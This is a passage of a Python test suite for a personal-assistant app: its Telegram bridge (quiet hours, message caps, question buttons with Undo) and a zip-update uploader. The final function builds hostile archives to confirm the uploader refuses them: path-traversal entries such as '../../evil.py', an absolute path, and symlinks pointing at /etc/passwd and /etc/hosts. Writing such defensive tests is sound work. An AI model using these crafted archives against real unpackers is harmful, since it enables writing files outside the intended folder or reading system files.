            k2 = re.search(r'"g:([0-9a-f]+)"', out[0]["markup"] if out else "")
            serve._run_limit_hit = lambda *a, **k: "You reached the 3 runs you set for today."
            n_start = starts[0]
            out = drive([tap("g:" + (k2.group(1) if k2 else "none"))])
            serve._run_limit_hit = lambda *a, **k: ""
            check("phone: Do it now keeps her daily run limit and says tonight",
                  starts[0] == n_start and texts(out)
                  and "not started" in texts(out)[0] and "tonight's run" in texts(out)[0],
                  str(texts(out)))
            P._watch.clear()
            # The one deferred start after a run that was going: limit-checked, once.
            calls = []

            def start_run():
                calls.append(1)
                return {"why": "You reached the 3 runs you set for today."}
            P.HOOKS["start_run"] = start_run
            P._bound.update(token="T", chat=CHAT)
            with open(os.path.join(P.QUEUE, "2026-12-17-130000-behind.md"), "w",
                      encoding="utf-8") as f:
                f.write("---\ntitle: behind\nstatus: pending\nvia: telegram\n---\n\nx\n")
            P._watch.append({"type": "run", "file": "2026-12-17-130000-behind.md",
                             "state": "behind", "asked": "x", "since": time.time()})
            del sent[:]
            P._check_watches()
            P._check_watches()
            check("phone: the deferred start after a busy run is tried once, under the limit",
                  len(calls) == 1 and not P._watch and len(sent) == 1
                  and "still queued" in sent[0]["text"], str(texts(sent)))
            P.HOOKS["start_run"] = serve.phone_start_run
            # The same, through phone_start_run's own limit check.
            serve._run_limit_hit = lambda *a, **k: "You reached the 3 runs you set for today."
            n_start = starts[0]
            with open(os.path.join(P.QUEUE, "2026-12-17-131500-behind.md"), "w",
                      encoding="utf-8") as f:
                f.write("---\ntitle: behind\nstatus: pending\nvia: telegram\n---\n\ny\n")
            P._watch.append({"type": "run", "file": "2026-12-17-131500-behind.md",
                             "state": "behind", "asked": "y", "since": time.time()})
            del sent[:]
            P._check_watches()
            serve._run_limit_hit = lambda *a, **k: ""
            check("phone: phone_start_run itself refuses a deferred start over the limit",
                  starts[0] == n_start and not P._watch and len(sent) == 1
                  and "3 runs you set" in sent[0]["text"], str(texts(sent)))
            for q in os.listdir(P.QUEUE):
                os.remove(os.path.join(P.QUEUE, q))

            # The model fails: filed exactly as before.
            fn = ladder(RuntimeError("model down"))
            out = drive([msg("pick up the dry cleaning")], text_fn=fn)
            check("phone: a failing model falls back to Filed ✓",
                  texts(out) == ["Filed ✓"]
                  and captured[-1] == "pick up the dry cleaning", str(out))
            out = drive([msg("buy stamps")], text_fn=None)
            check("phone: without the ladder the bridge files as it always has",
                  texts(out) == ["Filed ✓"], str(out))

            # A forward never reaches the ladder.
            fn = ladder({"tier": 2, "text": "Okay."})
            drive([msg("their words", forward_date=1)], text_fn=fn)
            check("phone: a forwarded message never reaches the ladder",
                  not fn.calls and dumped and "their words" in dumped[-1])

            # 7. A slow model never holds up the poll loop.
            gate = threading.Event()
            fn = ladder({"tier": 2, "text": "Okay."}, gate=gate)
            n_cap = len(captured)
            P.enqueue("T", CHAT, "one", fn, lambda t: captured.append(t), lambda: None)
            for _ in range(200):            # the worker has taken it and waits
                if P._worker["busy"]:
                    break
                time.sleep(0.01)
            t0 = time.time()
            out = drive([msg("two"), msg("three"), msg("four"), msg("five")],
                        text_fn=fn, wait=False)
            loop_secs = time.time() - t0
            filed_now = [t for t in texts(out) if t == "Filed ✓"]
            gate.set()
            P.drain(10)
            check("phone: typed text runs off the poll loop, and a backlog is filed at once",
                  loop_secs < 2 and len(filed_now) == 1 and captured[n_cap:][:1] == ["five"]
                  and len(captured) - n_cap == 5 and not P._load().get("inflight"),
                  f"{loop_secs:.2f}s {texts(out)} {captured[n_cap:]}")
            P._model_busy = lambda: True
            fn = ladder({"tier": 2, "text": "Okay."})
            out = drive([msg("while the orb talks")], text_fn=fn)
            P._model_busy = lambda: False
            check("phone: a message while the model is held elsewhere is filed at once",
                  not fn.calls and texts(out) == ["Filed ✓"], str(texts(out)))
            st = P._load()
            st["inflight"] = [{"id": "left", "text": "sent just before the stop"}]
            P._save(st)
            n_cap = len(captured)
            rescued = P.start(lambda t: captured.append(t), lambda: None)
            check("phone: a message a stopped server left behind is filed at the next start",
                  rescued == 1 and captured[n_cap:] == ["sent just before the stop"]
                  and not P._load().get("inflight"))

            # Capture only: notify stays silent.
            P._bound.update(token="T", chat=CHAT)
            capture_only[0] = True
            del sent[:]
            r = P.notify("nudge", "hello", key="k-silent")
            check("phone: capture-only keeps notify silent",
                  r == "silent" and not sent, r)
            capture_only[0] = False

            # The cap: three a day, answers not counted, a key once.
            del sent[:]
            rs = [P.notify("nudge", f"news {i}", key=f"cap{i}") for i in range(4)]
            rd = P.notify("done", "your answer", key="cap-done")
            rdup = P.notify("done", "your answer", key="cap-done")
            check("phone: the fourth unprompted message of the day is capped",
                  rs == ["sent", "sent", "sent", "capped"] and rd == "sent"
                  and rdup == "dup" and len(sent) == 4, f"{rs} {rd} {rdup}")
            # 12. Old keys are pruned like the told list.
            st = P._load()
            st["keys"]["ancient"] = "2026-01-01"
            P._save(st)
            P.notify("done", "another answer", key="prune-check")
            check("phone: old notify keys are pruned",
                  "ancient" not in P._load().get("keys", {}))

            # Quiet hours: held, then sent together once they end.
            P._now = lambda: _dt(2026, 12, 17, 23, 0)
            P._heard["at"] = 0.0
            del sent[:]
            h1 = P.notify("done", "held one", key="q1")
            h2 = P.notify("done", "held two", key="q2")
            held_quiet = not sent
            P._now = lambda: _dt(2026, 12, 18, 7, 30)
            P.tick("T", CHAT)
            check("phone: quiet hours hold messages and flush them as one",
                  h1 == h2 == "held" and held_quiet and len(sent) == 1
                  and "held one" in sent[0]["text"] and "held two" in sent[0]["text"],
                  str(sent))
            # 11. She is still writing at 23:10: her answer goes now; a nudge waits.
            P._now = lambda: _dt(2026, 12, 18, 23, 10)     # a fresh day's cap
            P.heard()
            del sent[:]
            r_done = P.notify("done", "your late answer", key="late1")
            r_nudge = P.notify("nudge", "a reminder", key="late2")
            promise = P._promise()
            P._heard["at"] = 0.0
            P._now = lambda: _dt(2026, 12, 19, 7, 30)
            P.tick("T", CHAT)
            check("phone: an answer she waits for at night is sent, other messages wait",
                  r_done == "sent" and r_nudge == "held" and "until 07:00" in promise
                  and len(sent) == 2 and sent[0]["text"] == "your late answer",
                  f"{r_done} {r_nudge} {texts(sent)}")
            # M3: at 23:30 a "back" and a "done" are held; she writes; the
            # next flush sends the answer alone and the other stays held.
            P._now = lambda: _dt(2026, 12, 18, 23, 30)
            P._heard["at"] = 0.0
            st = P._load()
            st["held"], st["outbox"] = [], {}
            P._save(st)
            del sent[:]
            hb = P.notify("back", "the bot is back", key="m3back")
            hd = P.notify("done", "her answer", key="m3done")
            P.heard()
            P.tick("T", CHAT)
            left = [h.get("key") for h in P._load().get("held") or []]
            check("phone: in quiet hours an answer goes alone, the rest stays held",
                  hb == hd == "held" and len(sent) == 1
                  and sent[0]["text"] == "her answer" and left == ["m3back"],
                  f"{hb} {hd} {texts(sent)} {left}")
            P._heard["at"] = 0.0
            P._now = lambda: _dt(2026, 12, 19, 7, 30)
            del sent[:]
            P.tick("T", CHAT)
            check("phone: what quiet hours held goes once they end",
                  len(sent) == 1 and "the bot is back" in sent[0]["text"]
                  and not P._load().get("held"), str(texts(sent)))
            # 14. A long held message fails on its second chunk: the retry
            # sends only what is left.
            P._now = lambda: _dt(2026, 12, 17, 23, 30)
            P.notify("done", "A" * 3800, key="long1")
            P.notify("done", "B" * 3790 + "TAIL", key="long2")
            P._now = lambda: _dt(2026, 12, 18, 7, 30)
            del sent[:]
            fail_on[0] = "TAIL"
            P.tick("T", CHAT)
            fail_on[0] = None
            P.tick("T", CHAT)
            n_first = sum(1 for m in sent if m["text"].startswith("While it was quiet"))
            check("phone: a failed chunk is retried without resending the ones before it",
                  n_first == 1 and len(sent) == 2 and "TAIL" in sent[1]["text"]
                  and not P._load().get("outbox"), str([len(m["text"]) for m in sent]))
            P._now = lambda: _dt(2026, 12, 17, 12, 0)
            logged = open(P.LOG, encoding="utf-8").read()
            check("phone: the log keeps decisions, never message text",
                  '"state": "capped"' in logged and '"state": "held"' in logged
                  and "held one" not in logged and "news 1" not in logged)

            # 6. The Mac slept: one line before the backlog, once per gap.
            fn = ladder({"tier": 2, "text": "Okay."})
            P._poll["last"] = time.time() - 3600
            out = drive([msg("pick up milk", age=3600), msg("and bread", age=3500)],
                        [msg("and eggs", age=3400)], text_fn=fn)
            lines = [t for t in texts(out) if "could not hear you" in t]
            check("phone: a long gap gets one catch-up line, before the backlog",
                  len(lines) == 1 and out[0]["text"] == lines[0]
                  and "2 things" in lines[0], str(texts(out)))
            P._poll["last"] = time.time() - 20
            out = drive([msg("sent while the bot was busy", age=200)], text_fn=fn)
            check("phone: a message only late because the bot was busy gets no line",
                  not any("could not hear" in t for t in texts(out)), str(texts(out)))

            # 9. Receipts: never the page's settings or another session's tick.
            snap = P.snapshot()
            with open(cfgp, "w", encoding="utf-8") as f:
                json.dump({"telegram": {"quiet": "22:30-07:00"}, "seen": 1}, f)
            with open(os.path.join(brain, "today.md"), "w", encoding="utf-8") as f:
                f.write("# Today\n\n## Do these three\n- [x] Call the bank\n")
            with open(people, "w", encoding="utf-8") as f:
                f.write("# People\n\n## A friend\n- **Last:** 2026-12-18\n")
            plain = P.receipt(snap)
            own = P.receipt(snap, only={"people.md", "config.json"})
            check("phone: a receipt names only the work's own files, never settings",
                  plain == P.UNKNOWN and "Changed on your Mac" not in plain
                  and own.startswith("Changed on your Mac: People")
                  and "Settings" not in own and "Today's plan" not in own,
                  plain + " | " + own)
            # The conversation's record: only the phone's own turns since it
            # started, never the folder-wide scan or the page's turns.
            saved_load = serve.SESS._load
            saved_busy = serve._convo_busy
            serve._convo_busy = lambda cid: False
            serve.SESS._load = lambda: {"convos": [{
                "id": "cz", "files": {"/x/brain/today.md": "2026-12-17T12:00:05"},
                "wrote": [
                    {"at": "2026-12-17T11:00:00", "files": ["/x/brain/old.md"],
                     "unattended": True},
                    {"at": "2026-12-17T12:00:01", "files": ["/x/brain/people.md"],
                     "unattended": True},
                    {"at": "2026-12-17T12:00:02", "files": ["/x/brain/orb.md"],
                     "unattended": False}]}, {"id": "cy", "files": {
                         "/x/brain/today.md": "2026-12-17T12:00:05"}}]}
            try:
                cs = serve._convo_state("cz", "2026-12-17T12:00:00")
                cs_none = serve._convo_state("cy", "2026-12-17T12:00:00")
            finally:
                serve.SESS._load, serve._convo_busy = saved_load, saved_busy
            check("phone: a filing receipt takes only the phone turn's own writes",
                  cs.get("files") == ["/x/brain/people.md"]
                  and cs_none.get("files") is None, f"{cs} {cs_none}")
            P._snap_put("wq", snap)
            P._watch.append({"type": "convo", "cid": "c8", "key": "wq",
                             "asked": "lunch", "since": time.time()})
            P.HOOKS["convo_state"] = lambda cid, since="": {"state": "done", "files": None}
            del sent[:]
            P._check_watches()
            check("phone: a filing turn with no record of its own writes names no file",
                  len(sent) == 1 and P.UNKNOWN in sent[0]["text"]
                  and "Today's plan" not in sent[0]["text"], str(texts(sent)))
            for state, want in (("failed", "failed on the Mac"),
                                ("working", "Still filing")):
                P._snap_put("w" + state, snap)
                P._watch.append({"type": "convo", "cid": "c9", "key": "w" + state,
                                 "asked": "lunch", "since": time.time() - 7200})
                P.HOOKS["convo_state"] = lambda cid, since="", s=state: {"state": s}
                del sent[:]
                P._check_watches()
                check(f"phone: a filing turn that is {state} is never reported as filed",
                      len(sent) == 1 and want in sent[0]["text"]
                      and not sent[0]["text"].startswith("Filed"), str(texts(sent)))
            P.HOOKS.pop("convo_state", None)

            # 15 and 16. can and did; where an answer came from.
            _AN._live_ws = lambda: [{"name": "Garden shed — spring", "fields": {}}]
            _AN._people = lambda: [{"name": "Sam Placeholder"}]
            with open(cfgp, "w", encoding="utf-8") as f:
                json.dump({"sources": ["~/somewhere"]}, f)
            c, d = P.can_text(), P.did_text()
            check("phone: can and did answer in words",
                  isinstance(c, str) and c.startswith("Connected right now")
                  and isinstance(d, str) and d.strip(), c[:80] + " | " + d[:80])
            check("phone: can leaves money out and builds its examples from her files",
                  "Bank" not in c and "spend" not in c
                  and "how is Garden shed going?" in c, c)
            check("phone: can and did are words the bridge knows",
                  P.is_can("what can you do?") and P.is_can("can")
                  and P.is_did("did") and not P.is_can("can you call the bank"))
            _AN.source = lambda q, strict=False: "the test label"
            check("phone: the source line comes from the lookups' own label",
                  P.source_line("anything", {"tier": 1}) == "From the test label, no model.")

            # 17. The sentinel watches what starts a run or a turn from the
            # phone, the fences those get, and what may message her.
            regs = _SEN.REGIONS.get("brain/tools/phone.py") or {}
            want = {"on_button", "notify", "_start_filing", "_check_watches",
                    "_may_speak", "is_quiet", "quiet_window", "_flush",
                    "catch_up", "CAP", "QUIET"}
            sregs = _SEN.REGIONS.get("brain/tools/serve.py") or {}
            swant = {"_start_agent", "voice_file_update", "phone_start_run",
                     "phone_do_now", "start_agent"}
            check("phone: the security check watches the phone's runs, turns and messages",
                  want <= set(regs) and swant <= set(sregs)
                  and "missing" not in _SEN._regions("brain/tools/phone.py", regs).values()
                  and "missing" not in _SEN._regions("brain/tools/serve.py",
                                                     {n: 1 for n in swant}).values(),
                  f"{sorted(want - set(regs))} {sorted(swant - set(sregs))}")
        finally:
            P.drain(10)
            for n, v in saved_tg.items():
                setattr(TG, n, v)
            for n, v in saved_p.items():
                setattr(P, n, v)
            P.HOOKS.clear()
            P.HOOKS.update(saved_hooks)
            for d in (P._watch, P._snaps, P._bound, P._asks, P._tapped):
                d.clear()
            P._poll["last"] = 0.0
            P._heard["at"] = 0.0
            serve.QUEUE, serve.start_agent, serve._run_limit_hit = saved_sv
            serve.RP.args, _AG.program = saved_rp_args, saved_prog
            _AN._live_ws, _AN._people = saved_an[0], saved_an[2]
            if saved_an[1] is not None:
                _AN.source = saved_an[1]


def _telegram_question_checks(serve):
    """Units 2.1 and 2.2 (17 Dec): one question rides each push, a tap applies
    it with an Undo, a reply answers a fact. The bridge's send and edit are
    stubbed and fed fake updates; the answer callables are questions.py's own
    on a temp brain. Nothing reaches Telegram, no model runs."""
    import questions as Q
    import sweep as SW
    import telegram_bridge as TG
    from datetime import timedelta
    names = ("_api", "_load", "_save", "_capture_only", "QSTATE", "BRAIN",
             "_qnow", "_morning_push_core", "_evening_push_core", "_news_push",
             "_update_reminder", "_school_push", "_routine_push", "_moment_push")
    saved_tg = {n: getattr(TG, n) for n in names}
    saved_q = (Q.BRAIN, SW.WORKSTREAMS, SW.CACHE, SW.QUESTIONS, serve.BRAIN,
               serve.WORKSTREAMS)
    saved_mod = sys.modules.get("phone", "absent")
    saved_fn = dict(TG._qfn)

    class _Stop(BaseException):
        pass

    CHAT = 4242
    with tempfile.TemporaryDirectory() as td:
        try:
            Q.BRAIN = serve.BRAIN = TG.BRAIN = td
            serve.WORKSTREAMS = SW.WORKSTREAMS = os.path.join(td, "workstreams.md")
            SW.CACHE = os.path.join(td, ".cache", "sweep.json")
            SW.QUESTIONS = os.path.join(td, "questions.md")
            os.makedirs(os.path.join(td, ".cache"))
            TG.QSTATE = os.path.join(td, ".cache", "telegram-questions.json")
            today = date.today()

            def w(name, text):
                with open(os.path.join(td, name), "w", encoding="utf-8") as f:
                    f.write(text)

            def r(name):
                try:
                    return open(os.path.join(td, name), encoding="utf-8").read()
                except OSError:
                    return ""
            w("workstreams.md", QWS)
            w("questions.md", "# Questions for you\n\n")
            w("config.json", json.dumps({"now": {"next": []}}) + "\n")
            w("today.md", "# Today\n\n## Do these three\n- [ ] Chase Other front\n")
            w(".cache/sweep.json", json.dumps({"asked": {}, "kept": [],
                                               "cleared": {}}) + "\n")
            ops = {"task_action": serve.task_action}
            for i, (kind, text, kw) in enumerate((
                    ("still_live", "Test front hasn't moved since 2 Aug. Is it "
                     "still live?", {"front": "Test front"}),
                    ("date", "When is Other front due?", {"front": "Other front"}),
                    ("free", "Did the bank send the new card?",
                     {"due": (today + timedelta(days=3)).isoformat()}))):
                opts = ["Yes", "Not yet"] if kind == "free" else None
                Q.add(kind, text, "A reason for it.", options=opts,
                      today=today - timedelta(days=30 + i), **kw)
            keys = {e["kind"]: e["key"] for e in Q.entries() if e["open"]}

            calls = []

            def answer(key, ans, channel="telegram"):
                calls.append(key)
                res = Q.apply(key, ans, channel=channel, ops=ops)
                if res.get("applied"):
                    return {"ok": True, "applied": True,
                            "receipt": res["receipt"], "undo": res["undo"]}
                if res.get("entry"):
                    Q.note_answer(res["entry"], ans, channel)
                return {"ok": True, "applied": False}

            def undo(token):
                return Q.undo(token)
            TG._qfn.update(answer=answer, undo=undo)

            sent, edits = [], []
            mid = [500]

            def api(token, method, **kw):
                if method == "getUpdates":
                    if not batches:
                        raise _Stop()
                    return {"ok": True, "result": batches.pop(0)}
                if method == "sendMessage":
                    if fail[0]:
                        raise OSError("network blip")
                    mid[0] += 1
                    sent.append(dict(kw, message_id=mid[0]))
                    return {"ok": True, "result": {"message_id": mid[0]}}
                if method in ("editMessageText", "editMessageReplyMarkup"):
                    edits.append(dict(kw, method=method))
                return {"ok": True, "result": {}}
            batches = []
            fail = [False]
            clock = [1_800_000_000.0]
            TG._api = api
            TG._load = lambda: {"token": "T", "chat_id": CHAT, "menu_v": 3}
            TG._save = lambda conf: None
            TG._capture_only = lambda: False
            TG._qnow = lambda: clock[0]
            for n in ("_news_push", "_update_reminder", "_school_push",
                      "_routine_push", "_moment_push", "_morning_push_core",
                      "_evening_push_core"):
                setattr(TG, n, lambda *a, **k: None)
            sys.modules["phone"] = None        # the bridge runs without phone.py
            conf = {"token": "T", "chat_id": CHAT}

            def push():
                del sent[:]
                TG._ask_push(conf)
                return list(sent)

            def buttons(m):
                mk = json.loads(m.get("reply_markup") or '{"inline_keyboard": []}')
                return [b for row in mk["inline_keyboard"] for b in row]

            # Selection: dated first, then the plan question on today's plan,
            # then the rest; one message per push; never twice in 48 hours.
            a = push()
            check("phone question: the dated one goes first, one message, "
                  "a button per option",
                  len(a) == 1 and a[0]["text"].startswith("Did the bank")
                  and "A reason for it." in a[0]["text"].split("\n")[1]
                  and [b["text"] for b in buttons(a[0])] == ["Yes", "Not yet"]
                  and all(len(b["callback_data"].encode()) <= 64
                          for b in buttons(a[0])), str(a)[:300])
            b = push()
            check("phone question: next the plan question that is on today's "
                  "plan, and a fact question says to reply",
                  len(b) == 1 and b[0]["text"].startswith("When is Other front")
                  and b[0]["text"].endswith("Reply to this message with the "
                                            "answer.")
                  and not buttons(b[0]), str(b)[:300])
            c = push()
            check("phone question: then the remaining one, with three buttons",
                  len(c) == 1 and c[0]["text"].startswith("Test front hasn't")
                  and [x["text"] for x in buttons(c[0])]
                  == ["Still live", "Park it", "Drop it"], str(c)[:300])
            check("phone question: nothing is sent twice inside 48 hours",
                  push() == [])
            clock[0] += 49 * 3600
            d = push()
            check("phone question: after 48 hours it may come again, dated first",
                  len(d) == 1 and d[0]["text"].startswith("Did the bank"),
                  str(d)[:200])
            clock[0] -= 49 * 3600
            st = TG._qload()
            check("phone question: the state sits in .cache beside the bridge's "
                  "other files, message ids mapped to keys",
                  os.path.exists(TG.QSTATE) and str(c[0]["message_id"])
                  in st["msgs"] and st["msgs"][str(c[0]["message_id"])]["key"]
                  == keys["still_live"], str(st)[:300])

            def tap(data, msg_id, chat=CHAT):
                return {"update_id": msg_id * 10, "callback_query": {
                    "id": "cb%d" % msg_id, "data": data,
                    "message": {"chat": {"id": chat}, "message_id": msg_id}}}

            def reply(text, to, chat=CHAT):
                return {"update_id": to * 10 + 1, "message": {
                    "message_id": to + 1000, "date": 0,
                    "chat": {"id": chat, "type": "private"},
                    "from": {"id": chat}, "text": text,
                    "reply_to_message": {"message_id": to}}}

            filed = []

            def drive(*ups, undo_fn=undo):
                batches[:] = [list(ups)]
                del sent[:], edits[:]
                try:
                    TG.run(lambda t: filed.append(t), lambda: None, None,
                           lambda t, mode="dump", files=None: filed.append(t),
                           None, None, None, None, None, None,
                           answer, undo_fn)
                except _Stop:
                    pass
                TG._qjoin()

            # A wrong chat's tap is ignored.
            before = r("workstreams.md")
            drive(tap("q:%s:1" % keys["still_live"], c[0]["message_id"], 999))
            check("phone question: a tap from another chat does nothing",
                  r("workstreams.md") == before and not edits
                  and not [m for m in sent if m.get("chat_id") == 999])
            # A tap applies; the message becomes the receipt with Undo.
            drive(tap("q:%s:1" % keys["still_live"], c[0]["message_id"]))
            e = edits[0] if edits else {}
            check("phone question: a tap applies and the message shows the "
                  "receipt and one Undo",
                  "- **Status:** Parked" in r("workstreams.md")
                  and e.get("method") == "editMessageText"
                  and e.get("text") and "Test front" in e["text"]
                  and [x["text"] for x in buttons(e)] == ["Undo"], str(e)[:300])
            # Undo puts the files and the question back.
            drive(tap("qu:%s" % keys["still_live"], c[0]["message_id"]))
            e = edits[0] if edits else {}
            check("phone question: Undo restores the files and the question "
                  "with its buttons",
                  r("workstreams.md") == before and e.get("text") == c[0]["text"]
                  and len(buttons(e)) == 3, str(e)[:300])
            # A reply that answers an options question, then undone: the
            # question gets its buttons back.
            drive(reply("Park it", c[0]["message_id"]))
            rid = mid[0]
            ok1 = ("- **Status:** Parked" in r("workstreams.md") and len(sent) == 1
                   and [x["text"] for x in buttons(sent[0])] == ["Undo"]
                   and not filed)
            drive(tap("qu:%s" % keys["still_live"], rid))
            back = [x for x in edits if x["method"] == "editMessageReplyMarkup"]
            check("phone question: a reply answered it, and its Undo brings "
                  "the question's buttons back",
                  ok1 and r("workstreams.md") == before and back
                  and back[0]["message_id"] == c[0]["message_id"]
                  and len(buttons(back[0])) == 3, str(edits)[:300])
            # A button that queues: said plainly, no Undo.
            ban = [m for m in a][0]
            drive(tap("q:%s:0" % keys["free"], ban["message_id"]))
            e = edits[0] if edits else {}
            check("phone question: an answer the code cannot apply says the "
                  "brain will work on it",
                  e.get("text") == "The brain will work on it."
                  and not buttons(e), str(e)[:300])
            # A settled question: said so, nothing raised.
            Q.apply(keys["still_live"], "Still live", ops=ops)
            n_calls = len(calls)
            drive(tap("q:%s:1" % keys["still_live"], c[0]["message_id"]))
            check("phone question: a question answered elsewhere is said to be "
                  "settled and the answer call is not made",
                  [x.get("text") for x in edits] == ["Already settled."]
                  and len(calls) == n_calls
                  and "Parked" not in r("workstreams.md"), str(edits)[:300])

            # A reply files a date and shows the receipt.
            fact = b[0]["message_id"]
            drive(reply("28 Jan", fact))
            check("phone question: a reply to a fact question files the date "
                  "and sends the receipt with Undo",
                  "- **Due:** 20" in r("workstreams.md") and len(sent) == 1
                  and [x["text"] for x in buttons(sent[0])] == ["Undo"]
                  and not filed, str(sent)[:300])
            rid = mid[0]
            drive(tap("qu:%s" % keys["date"], rid))
            check("phone question: that Undo takes the date back",
                  "- **Due:** 20" not in r("workstreams.md"), "")
            # A reply to anything else keeps today's behaviour.
            del filed[:]
            drive(reply("pick up the parcel", 77))
            check("phone question: a reply to another message is filed as before",
                  filed == ["pick up the parcel"]
                  and not any(m["text"] == "Already settled." for m in sent),
                  str(sent)[:200] + str(filed))
            # A reply from another chat is ignored.
            del filed[:]
            drive(reply("28 Jan", fact, 999))
            check("phone question: a reply from another chat does nothing",
                  not filed and not sent and "- **Due:** 20" not in
                  r("workstreams.md"))
            # An Undo the server refuses: a fixed sentence, not its words.
            drive(reply("28 Jan", fact))
            rid = mid[0]

            def refuse(token):
                raise ValueError("something changed it since")
            drive(tap("qu:%s" % keys["date"], rid), undo_fn=refuse)
            check("phone question: an Undo that is refused says so in one "
                  "fixed sentence",
                  [x.get("text") for x in edits] == ["That can't be undone now."],
                  str(edits)[:300])
            # Capture-only privacy sends no question.
            TG._capture_only = lambda: True
            clock[0] += 49 * 3600
            check("phone question: capture-only privacy sends none", push() == [])
            TG._capture_only = lambda: False
            # The morning job's own process has no callables; it still asks.
            Q.add("free", "Is the lease renewal signed yet?", "A reason.",
                  today=today - timedelta(days=40))
            lease = [x["key"] for x in Q.entries() if x["open"]][0]
            TG._qfn.update(answer=None, undo=None)
            f1 = push()
            check("phone question: a process with no answer callable still "
                  "sends the question (the server's bridge handles the tap)",
                  len(f1) == 1 and f1[0]["text"].startswith("Is the lease"),
                  str(f1)[:200])
            # A send that fails still counts as an attempt.
            clock[0] += 49 * 3600
            fail[0] = True
            f2 = push()
            fail[0] = False
            hit = [k for k, t in TG._qload()["sent"].items() if t == clock[0]]
            f3 = push()
            txt = {x["key"]: x["text"] for x in Q.entries()}
            check("phone question: a failed send is recorded, so that question "
                  "is not picked first on every push for good",
                  f2 == [] and len(hit) == 1 and f3
                  and not f3[0]["text"].startswith(txt[hit[0]][:20]),
                  str(hit) + str(f3)[:200])
            # The text is capped well under Telegram's limit.
            big = TG._question_text({"text": "x" * 5000, "why": "A reason.",
                                     "options": []})
            check("phone question: a long question is cut to fit one message",
                  len(big) <= 3500 and big.endswith("Reply to this message "
                                                    "with the answer.")
                  and "\nA reason.\n" in big, str(len(big)))
            # A push that was skipped, failed, or sent nothing asks nothing;
            # one that went out asks once.
            clock[0] += 49 * 3600
            conf2 = {"token": "T", "chat_id": CHAT}

            def go(fn, c2):
                del sent[:]
                try:
                    fn(c2)
                except Exception:                       # noqa: BLE001
                    pass
                return list(sent)

            TG._morning_push_core = lambda c2, cutoff=11, final=False: None
            check("phone question: a skipped morning push sends no question",
                  go(TG._morning_push, dict(conf2, plan_sent="d")) == [])

            def boom(c2, cutoff=11, final=False):
                c2["plan_sent"] = "2026-12-17"
                raise OSError("send failed")
            TG._morning_push_core = boom
            check("phone question: a failed morning push sends no question",
                  go(TG._morning_push, dict(conf2)) == [])

            def quiet(c2):
                c2["evening_sent"] = "2026-12-17"
                return False
            TG._evening_push_core = quiet
            check("phone question: an evening with nothing to report sends no "
                  "question", go(TG._evening_push, dict(conf2)) == [])

            def loud(c2):
                c2["evening_sent"] = "2026-12-17"
                return True
            TG._evening_push_core = loud
            g1 = go(TG._evening_push, dict(conf2))
            check("phone question: an evening message that went out carries "
                  "one question", len(g1) == 1, str(g1)[:200])
        finally:
            for n, v in saved_tg.items():
                setattr(TG, n, v)
            TG._qfn.update(saved_fn)
            (Q.BRAIN, SW.WORKSTREAMS, SW.CACHE, SW.QUESTIONS, serve.BRAIN,
             serve.WORKSTREAMS) = saved_q
            if saved_mod == "absent":
                sys.modules.pop("phone", None)
            else:
                sys.modules["phone"] = saved_mod


def _update_checks():
    """The page's update upload (21 Dec, C2b): the zip guards refuse before
    anything is unpacked, the preview names the alarm's watched parts, and
    Apply stays behind her fingerprint. Temp folders only."""
    import inspect
    import shutil
    import zipfile
    import sentinel as SN
    import serve
    import update as UP

    def zip_of(entries, link=None):
        import io
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            for name, data in entries:
                z.writestr(name, data)
            if link:
                info = zipfile.ZipInfo(link)
                info.external_attr = (0o120777 << 16)
                z.writestr(info, "/etc/passwd")
        return buf.getvalue()

    def refuses(blob, target):
        try:
            p = UP.stage(blob, target)
        except ValueError as exc:
            return str(exc)
        shutil.rmtree(p["dir"], ignore_errors=True)
        return ""

    brain = [("life-brain/brain/tools/x.py", "x = 1\n"),
             ("life-brain/brain/config.json", "{}")]
    with tempfile.TemporaryDirectory() as td:
        tgt = os.path.join(td, "mine")
        os.makedirs(os.path.join(tgt, "brain", "tools"))
        _write(os.path.join(tgt, "brain"), "config.json", "{}")
        check("update: a zip reaching outside its folder is refused",
              "outside" in refuses(zip_of(brain + [("life-brain/../../evil.py", "")]), tgt)
              and "outside" in refuses(zip_of(brain + [("/abs.py", "")]), tgt))
        check("update: a zip holding a link is refused",
              "link" in refuses(zip_of(brain, link="life-brain/brain/tools/l"), tgt))
        check("update: a file that isn't a zip, or a zip that isn't a brain, "
              "is refused",
              "zip" in refuses(b"#!/bin/sh\n", tgt)
              and "brain package" in refuses(zip_of([("a.txt", "hi")]), tgt))
        saved = UP.MAX_ZIP_BYTES
        UP.MAX_ZIP_BYTES = 10
        try:
            check("update: an upload over the size cap is refused",
                  "MB" in refuses(zip_of(brain), tgt))
        finally:
            UP.MAX_ZIP_BYTES = saved
        os.symlink("/etc/hosts", os.path.join(tgt, "brain", "tools", "lnk"))
        try:
            UP.code_files(tgt)
            linked = ""
        except ValueError as exc:
            linked = str(exc)
        check("update: a package folder holding a link is refused", "link" in linked)
        # The preview: a watched serve.py function and a watched file count,
        # an unwatched change beside them does not.
        src = os.path.join(td, "new")
        for root in (tgt, src):
            os.makedirs(os.path.join(root, "brain", "tools"), exist_ok=True)
            _write(os.path.join(root, "brain"), "config.json", "{}")
        os.remove(os.path.join(tgt, "brain", "tools", "lnk"))
        old_srv = "def _guard(self):\n    return 1\n\ndef other():\n    return 1\n"
        _write(os.path.join(tgt, "brain", "tools"), "serve.py", old_srv)
        _write(os.path.join(src, "brain", "tools"), "serve.py",
               old_srv.replace("return 1\n\ndef", "return 2\n\ndef"))
        _write(os.path.join(tgt, "brain", "tools"), "run_policy.py", "a = 1\n")
        _write(os.path.join(src, "brain", "tools"), "run_policy.py", "a = 2\n")
        _write(os.path.join(src, "brain", "tools"), "plain.py", "b = 1\n")
        p = UP.preview(src, tgt)
        got = sorted((w["file"], w["what"]) for w in p["watched"])
        check("update: the preview names the watched parts that change, only",
              got == sorted([("brain/tools/serve.py",
                              SN.REGIONS["brain/tools/serve.py"]["_guard"]),
                             ("brain/tools/run_policy.py",
                              SN.FILES["brain/tools/run_policy.py"])])
              and p["new"] == ["brain/tools/plain.py"], str(got))
        _write(os.path.join(src, "brain", "tools"), "plain.py", "b = 2\n")
        check("update: a package changed after its check has another hash",
              UP.digest(src, p["files"]) != p["digest"])
        _write(os.path.join(src, "brain", "tools"), "serve.py",
               old_srv.replace("return 1\n\ndef other():\n    return 1",
                               "return 1\n\ndef other():\n    return 3"))
        check("update: an unwatched change in a big file is not a safety change",
              [w for w in UP.preview(src, tgt)["watched"]
               if w["file"] == "brain/tools/serve.py"] == [])
